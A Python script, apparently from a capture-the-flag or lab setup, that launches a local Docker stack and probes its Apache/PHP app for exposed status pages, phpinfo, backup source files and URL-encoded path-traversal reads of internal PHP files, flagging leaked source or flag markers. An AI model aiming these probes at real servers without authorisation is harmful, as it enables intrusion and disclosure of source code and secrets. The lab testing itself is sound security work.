#!/usr/bin/env python3
from __future__ import annotations

import json
import os
import re
import subprocess
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ROOT = Path(__file__).resolve().parent
BASE = f"http://127.0.0.1:{os.environ.get('APP_PORT', '28080')}"
CONTAINER = "xdd-codex08-local"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


OPENER = urllib.request.build_opener(NoRedirect)


def run(cmd: list[str], **kwargs) -> subprocess.CompletedProcess[str]:
    env = dict(os.environ)
    env.setdefault("DOCKER_HOST", f"unix://{Path.home()}/.colima/default/docker.sock")
    return subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=env, **kwargs)


def ensure_stack() -> None:
    ps = run(["docker", "ps", "--filter", f"name=^{CONTAINER}$", "--format", "{{.Names}}"], timeout=10)
    if CONTAINER in ps.stdout.splitlines():
        return
    env = dict(os.environ)
    env["APP_PORT"] = os.environ.get("APP_PORT", "28080")
    env["REVIEW_PORT"] = os.environ.get("REVIEW_PORT", "28081")
    env.setdefault("DOCKER_HOST", f"unix://{Path.home()}/.colima/default/docker.sock")
    p = subprocess.run(["bash", str(ROOT / "02_build_run_local_stack.sh")], cwd=ROOT, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=env, timeout=180)
    if p.returncode != 0:
        raise RuntimeError(f"stack failed\n{p.stdout[-4000:]}\n{p.stderr[-4000:]}")


def req(path: str, method: str = "GET"):
    request = urllib.request.Request(BASE + path, method=method)
    try:
        with OPENER.open(request, timeout=10) as res:
            return res.status, dict(res.headers), res.read(200_000)
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read(200_000)


def classify(body: bytes, headers: dict) -> dict:
    text = body.decode("utf-8", "replace")
    return {
        "content_type": headers.get("Content-Type", ""),
        "csp": headers.get("Content-Security-Policy", ""),
        "len": len(body),
        "has_php_source": "<?php" in text or "function page_headers" in text or "folio_frame" in text,
        "has_private_marker": "PRIVATE_RECEIPT" in text or "NHNC{" in text or "sample_receipt" in text,
        "has_apache_status": "Apache Server Status" in text or "Server Version:" in text,
        "has_directory_index": "Index of /" in text,
        "prefix": text[:240],
    }


def main() -> int:
    ensure_stack()
    paths = [
        "/server-status",
        "/server-info",
        "/phpinfo.php",
        "/info.php",
        "/index.php~",
        "/view.php~",
        "/drop.php~",
        "/draft.php~",
        "/index.phps",
        "/view.phps",
        "/assets/",
        "/assets/..%2f..%2fsrc%2fcommon.php",
        "/%2e%2e/src/common.php",
        "/..%2fsrc%2fcommon.php",
        "/app/src/common.php",
        "/src/common.php",
        "/ext/folio/prebuilt/folio.so",
        "/assets/app.css/..%2f..%2fview.php",
        "/view.php%2f..%2fsrc%2fcommon.php",
    ]
    results = []
    for path in paths:
        status, headers, body = req(path)
        row = {"path": path, "status": status}
        row.update(classify(body, headers))
        results.append(row)
    interesting = [
        r for r in results
        if r["status"] not in {403, 404}
        or r["has_php_source"]
        or r["has_private_marker"]
        or r["has_apache_status"]
        or r["has_directory_index"]
    ]
    report = {"base": BASE, "results": results, "interesting": interesting}
    (ROOT / "38_apache_public_surface_probe.json").write_text(json.dumps(report, indent=2, sort_keys=True))
    lines = ["# apache public surface probe", f"base={BASE}"]
    for r in results:
        flags = ",".join(k for k in ["has_php_source", "has_private_marker", "has_apache_status", "has_directory_index"] if r[k])
        lines.append(f"{r['path']}: status={r['status']} ct={r['content_type']!r} flags={flags or '-'}")
    lines.append("interesting_count=" + str(len(interesting)))
    (ROOT / "38_apache_public_surface_probe.out").write_text("\n".join(lines) + "\n")
    print("\n".join(lines))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
